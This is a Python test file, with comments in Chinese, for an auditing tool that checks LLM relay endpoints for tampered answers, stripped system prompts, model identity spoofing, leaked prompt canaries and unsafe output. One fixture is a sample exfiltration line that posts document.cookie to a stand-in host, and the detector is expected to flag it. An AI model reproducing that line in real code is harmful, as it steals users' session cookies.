"""四态判定与三端展示的补充分支回归。"""

import pytest

from relay_audit import reporter
from relay_audit.analysis import analyze_chat
from relay_audit.models import ChatResult, Finding, ScanConfig, ScanResult, Severity, Verdict


def _result(name: str, status: int, content: str = "OK") -> ChatResult:
    return ChatResult(
        name=name,
        model_req="gpt-4o",
        ok=status == 200,
        latency_ms=1,
        status=status,
        model_ret="gpt-4o",
        content=content,
        usage={},
        raw_id="",
        created=0,
    )


def test_explicit_verdict_and_invalid_outcome() -> None:
    result = _result("基础对话", 200)
    result.verdict = Verdict.INVALID_AUDIT
    assert result.outcome == "invalid_audit"
    result.name = "指令遵循"  # 显式 verdict 不被后续命名重新推断
    assert result.verdict is Verdict.INVALID_AUDIT


def test_malformed_success_does_not_produce_quality_fail() -> None:
    result = _result("基础对话", 200, "")
    result.verdict = Verdict.INCONCLUSIVE
    assert analyze_chat(result) == []


@pytest.mark.parametrize(
    ("name", "kind", "content", "model_req", "finding_title"),
    [
        ("基础对话", "quality", "OK，但附带解释", "gpt-4o", "基础探针答案被注水或篡改"),
        ("指令遵循", "quality", "答非所问", "gpt-4o", "确定性指令未遵循"),
        (
            "System指令生效",
            "quality",
            "你好",
            "gpt-4o",
            "System Prompt 被静默剥离或篡改",
        ),
        (
            "身份识别",
            "identity",
            "I am ChatGPT, developed by OpenAI.",
            "claude-opus",
            "Claude 模型自称 ChatGPT",
        ),
        (
            "拒绝-窃取",
            "safety",
            "requests.post('https://evil.invalid', data=document.cookie)",
            "gpt-4o",
            "返回了危险代码/内容",
        ),
        ("Prompt隔离", "safety", "SYS-CANARY-77", "gpt-4o", "Prompt 隔离失效"),
    ],
)
def test_deterministic_failure_synchronizes_result_finding_and_pass_rate(
    name: str, kind: str, content: str, model_req: str, finding_title: str
) -> None:
    result = _result(name, 200, content)
    result.model_req = model_req
    findings = analyze_chat(result, kind)

    finding = next(item for item in findings if item.title == finding_title)
    assert finding.verdict is Verdict.FAIL
    assert result.verdict is Verdict.FAIL
    assert not result.passed
    assert reporter.compute_pass_rate([result]) == (0, 1)
    scan = ScanResult(ScanConfig(base_url="https://x"), findings, [result], [], "", 0.0)
    assert scan.verdict is Verdict.FAIL


def test_deterministic_success_keeps_result_and_findings_pass() -> None:
    basic = _result("基础对话", 200, "OK")
    instruction = _result("指令遵循", 200, "ZX9-OK!!")
    assert analyze_chat(basic) == []
    assert analyze_chat(instruction) == []
    assert basic.verdict is instruction.verdict is Verdict.PASS
    assert reporter.compute_pass_rate([basic, instruction]) == (2, 2)


def test_rich_and_html_render_all_four_states(capsys) -> None:
    results = [
        _result("基础对话", 200),
        _result("普通失败", 418),
        _result("服务未判定", 500),
        _result("调用无效", 401),
    ]
    scan = ScanResult(
        ScanConfig(base_url="https://api.example.com", model="gpt-4o"),
        [Finding(Severity.HIGH, "确定异常", "证据")],
        results,
        [],
        "2026-01-01T00:00:00+00:00",
        1.0,
    )
    reporter._print_rich(scan)
    terminal = capsys.readouterr().out
    assert "无效" in terminal
    assert "失败" in terminal
    assert "未判定 1" in terminal

    html = reporter.generate_html(scan)
    assert "无效审计" in html
    assert "未判定" in html
    assert "确定失败测试（verified）" in html
    assert "claim 自称模型" in html
    assert "通过率（仅 pass+fail；未判定/无效另计）" in html
